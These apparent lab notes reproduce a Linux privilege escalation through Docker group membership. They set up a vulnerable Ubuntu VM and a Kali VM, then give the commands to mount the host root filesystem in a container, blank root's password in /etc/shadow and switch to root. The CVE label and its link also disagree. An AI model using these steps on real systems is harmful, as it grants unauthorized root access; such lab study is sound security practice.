## CVE
~~[[CVE: 2020-7991]Adive Framework 2.0.8 - Cross-Site Request Forgery (Change Admin Password)](https://www.exploit-db.com/exploits/47966)~~

[[CVE: 2021-21184]Docker Container Privilege Escalation](https://nvd.nist.gov/vuln/detail/CVE-2021-21284)

[Linux Privilege Escalation - Docker Group](https://www.youtube.com/watch?v=pRBj2dm4CDU)

## Setup
* Obtain an Ubuntu VM ISO and set up the Ubuntu box that will host Docker with it.
* Install an older version of Docker that is vulnerable to the exploit.
> * Uninstall any versions of docker that are already on the Ubuntu VM. `sudo apt remove docker docker-engine docker.io`
> * Install packages to let apt install packages over HTTPS. `sudo apt install apt-transport-https ca-certificates curl software-properties-common`
> * Add the docker GPG key. `curl -fsSL https://download.docker.com/linux/ubuntu/gpg | sudo apt-key add -`
> * Add the docker repository. `sudo add-apt-repository "deb [arch=amd64] https://download.docker.com/linux/ubuntu $(lsb_release -cs) stable"`
> * Update the apt cache. `sudo apt-get update`
> * See what versions are available to install. `sudo apt-cache madison docker-ce`
> * Install the older version of docker. `sudo apt-get install docker-ce=5:20.10.1~3-0~ubuntu-focal docker-ce-cli=5:20.10.1~3-0~ubuntu-focal containerd.io`
> * Ensure Docker was installed and is the older version. `docker -v`
* Create a low privilege account without sudo access in the Docker group on the Ubuntu VM (lowpriv_elf).
* Install SSH on the Ubuntu VM.
> * Download and install SSH. `sudo apt-get install openssh-server`
> * Enable SSH. `sudo systemctl enable ssh`
> * Start SSH. `sudo systemctl start ssh`
* Setup a Kali VM on the same network as the Ubuntu VM.

## Execution
* From the Kali VM, SSH into the lowpriv account on the Ubuntu VM.
* `docker run -v /:/mnt -it alpine`
* Inside the docker container you just created if you `ls` you will see the root file system of the container, but if you `cd` into `mnt` and `ls` you will see that it contains the root file system of the host system which has been volume mounted.
* `vi /mnt/etc/shadow` edit the /etc/shadow file of the host system and delete the password field of root so that there is no password set.
* Save your changes to /etc/shadow and exit the docker container to go back to lowpriv_elf@ubuntu.
* `su - root` and you should able to elevate to root from lowpriv_elf because there is no root password.
